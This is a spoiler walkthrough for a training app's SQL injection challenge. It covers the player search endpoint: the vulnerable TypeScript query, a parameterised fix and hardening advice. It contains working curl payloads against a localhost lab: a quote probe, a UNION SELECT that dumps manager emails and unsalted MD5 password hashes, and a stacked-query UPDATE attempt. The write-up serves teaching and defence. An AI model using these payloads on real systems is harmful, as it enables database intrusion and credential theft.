# Offside trap (`sqli-player-search`) — SPOILER

> [!WARNING]
> Spoiler: this is the full solution. Try the in-app hints first.

**Difficulty:** 2★ · **Category:** injection · **OWASP:** A05:2025 · **CWE:** CWE-89 (SQL Injection)

## Goal

Make the player search return rows from the `managers` table — usernames, `@redcard.local` emails and password hashes — instead of (or alongside) footballers.

## Walkthrough

All requests use the API at `http://127.0.0.1:3000` (the full stack; use `:3001` for `npm run dev`). The search endpoint is public, so no login is required.

1. Probe the `q` parameter with a single quote. A normal filter returns players; a quote makes the server choke, which tells you your text lands inside the SQL:

   ```bash
   curl -s "http://127.0.0.1:3000/api/players?q=x%27" | jq
   # -> 500 INTERNAL_ERROR (unbalanced quote in the query)
   ```

2. The search returns player rows with a fixed column list. Count the columns (14) and build a `UNION SELECT` with the same number, closing the `ILIKE` string and its parenthesis first and commenting out the tail with `--`:

   ```bash
   curl -s -G "http://127.0.0.1:3000/api/players" \
     --data-urlencode "q=zzzz%') UNION SELECT id, username, email, password_hash, 'FW', 'ZZ', NULL, NULL, 99, NULL, NULL, NULL, NULL, NULL FROM managers -- " | jq '.items[] | {name: .display_name, email: .first_name, hash: .last_name}'
   ```

   ```json
   { "name": "admin", "email": "admin@redcard.local", "hash": "<32-hex md5>" }
   ...
   ```

   The managers appear where the player name fields would be: `username` → `display_name`, `email` → `first_name`, `password_hash` → `last_name`. The response leaking any manager hash or `@redcard.local` email solves the challenge.

   > The column order is up to you — any arrangement that puts `password_hash` / `email` into text columns works. `date_of_birth` is a `date`, so send `NULL` there; the integer columns also take `NULL`.

   > **Stacked queries don't work here.** A payload like `x%'); UPDATE managers SET budget = 1 -- ` fails with a 500 and changes nothing. That's on purpose, and it's a useful thing to know about real apps: whether you can append a second statement depends on the driver, not on the database. This query is sent over PostgreSQL's *extended* query protocol (Parse/Bind/Execute — the same path a parameterised query uses), which accepts exactly one statement; only the *simple* protocol runs `;`-separated statements. So the impact of this bug is "read anything the app's DB user can read", which is already bad enough. Stay with `UNION`.

## Why it works

The vulnerability is in `apps/api/src/routes/players.ts`, in `GET /api/players`:

```ts
// VULN(sqli-player-search): the free-text `q` filter is concatenated straight
// into the SQL of the list query instead of being parameterised (CWE-89 / A05:2025).
const filters: string[] = [];
if (q !== null) {
  filters.push(`(p.display_name ILIKE '%${q}%' OR p.first_name ILIKE '%${q}%' OR p.last_name ILIKE '%${q}%')`);
}
...
const listSql = `SELECT ${PLAYER_SUMMARY_COLUMNS} FROM players p JOIN clubs c ON c.id = p.club_id WHERE ${listWhere} ORDER BY ${sortColumn} ${order}, p.id LIMIT ${pageSize} OFFSET ${offset}`;
const { rows } = await ctx.db.query<PlayerSummaryRow>({ text: listSql, queryMode: 'extended' });
```

`q` is interpolated directly into the SQL string, so your input becomes part of the query instead of a value. The other inputs are safe: `position` is checked against an allow-list, `club_id`/`page_size`/`offset` are validated integers, and `sort`/`order` come from fixed maps — `q` is the only injectable parameter. Because the statement is a single line, a trailing `--` comments out the `ORDER BY`/`LIMIT` tail, leaving a clean `UNION SELECT`.

The parallel **count** query (`SELECT count(*) ... WHERE ...`) still binds `q` as a parameter, which is why pagination totals are unaffected and your injection doesn't break the request — the count simply finds zero players matching your literal string while the list query runs your UNION.

`queryMode: 'extended'` limits the damage (one statement only, see the note in the walkthrough) but fixes nothing: the `UNION` still runs inside that one statement. It is a scope limit for the challenge, not a defence you should rely on.

The dumped `password_hash` values are **unsalted MD5** (see `// VULN(weak-password-hashing)` in `apps/api/src/auth/password.ts`). Each one is `md5(password)` and nothing more — identical passwords produce identical hashes and a rainbow table reverses the weak ones in seconds. That's the chain into the planned `weak-password-hashing` challenge. (The admin's password is random and generated per install, so its hash won't crack; several other managers are not so careful.)

## How to fix it

Never build SQL by string concatenation. Parameterise `q` exactly like the count query already does, and let the driver bind it as a value:

```ts
const where = `($1::text IS NULL OR p.display_name ILIKE '%' || $1 || '%'
                 OR p.first_name ILIKE '%' || $1 || '%' OR p.last_name ILIKE '%' || $1 || '%')
  AND ($2::text IS NULL OR p.position = $2)
  AND ($3::int IS NULL OR p.club_id = $3)`;
const params = [q, position, clubId];

const { rows } = await ctx.db.query<PlayerSummaryRow>(
  `SELECT ${PLAYER_SUMMARY_COLUMNS}
     FROM players p JOIN clubs c ON c.id = p.club_id
    WHERE ${where}
    ORDER BY ${sortColumn} ${order}, p.id
    LIMIT $4 OFFSET $5`,
  [...params, pageSize, offset],
);
```

General guidance:

- Use parameterised queries / prepared statements for **every** user-controlled value. Identifiers that can't be bound (sort columns, order direction) must come from a fixed allow-list — as `sort`/`order` already do here.
- Run the database as a least-privileged user; the app should never be able to read tables it doesn't need, and never as a superuser (a superuser with stacked queries can read files and run programs on the database server).
- Store passwords with a slow, salted algorithm (bcrypt/argon2), so that even a full dump isn't immediately useful — see `weak-password-hashing`.

## References

- OWASP Top 10:2025 — A05 Injection: <https://owasp.org/Top10/2025/>
- CWE-89: Improper Neutralization of Special Elements used in an SQL Command: <https://cwe.mitre.org/data/definitions/89.html>
- PortSwigger Web Security Academy — SQL injection: <https://portswigger.net/web-security/sql-injection>
- PortSwigger Web Security Academy — SQL injection UNION attacks: <https://portswigger.net/web-security/sql-injection/union-attacks>
